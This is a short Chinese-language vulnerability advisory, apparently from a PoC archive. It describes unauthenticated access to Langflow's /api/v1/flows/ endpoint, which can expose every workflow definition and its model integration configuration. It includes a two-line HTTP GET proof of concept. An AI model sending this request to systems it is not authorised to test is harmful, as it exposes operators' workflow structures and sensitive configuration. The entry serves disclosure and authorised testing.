---
title: Langflow /api/v1/flows/ 未授权访问漏洞
cve: ''
severity: 高危
type: 未授权访问
vendor: langflow
product: ''
published: '2026-09-29'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/Sqw8ojupvvDQqLbVZS2MEnv23kgK9s38os1Cq0ifx-6H-QX2XCY7CwugqX_iv54Mht51oZy-SiAluFCy0BUcBgBpUD3R
references:
- https://gobysec.net/updates#
---

# Langflow /api/v1/flows/ 未授权访问漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Sqw8ojupvvDQqLbVZS2MEnv23kgK9s38os1Cq0ifx-6H-QX2XCY7CwugqX_iv54Mht51oZy-SiAluFCy0BUcBgBpUD3R) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：未授权访问
- **收录日期**：2026-09-29
- **PoC 状态**：Public

## 描述

Langflow 是 DataStax/IBM 体系下的开源低代码 AI 工作流与智能体构建平台（GitHub 约 154k star），提供可视化工作流编排、组件节点管理与大模型应用集成能力，广泛用于企业 AI 应用与智能体搭建场景。其 /api/v1/flows/ 接口在未启用认证的部署中可被未授权访问，接口直接返回全部工作流定义的 JSON 数据，泄露工作流结构、组件节点与模型集成配置等敏感信息，并可为后续攻击提供侦察基础。

## PoC

```http
GET /api/v1/flows/ HTTP/1.1
Host:
```

独立文件：[`pocs/2026/2026_langflow-api-v1-flows-未授权访问漏洞.http`](../../pocs/2026/2026_langflow-api-v1-flows-未授权访问漏洞.http)


## 参考链接

- https://gobysec.net/updates#
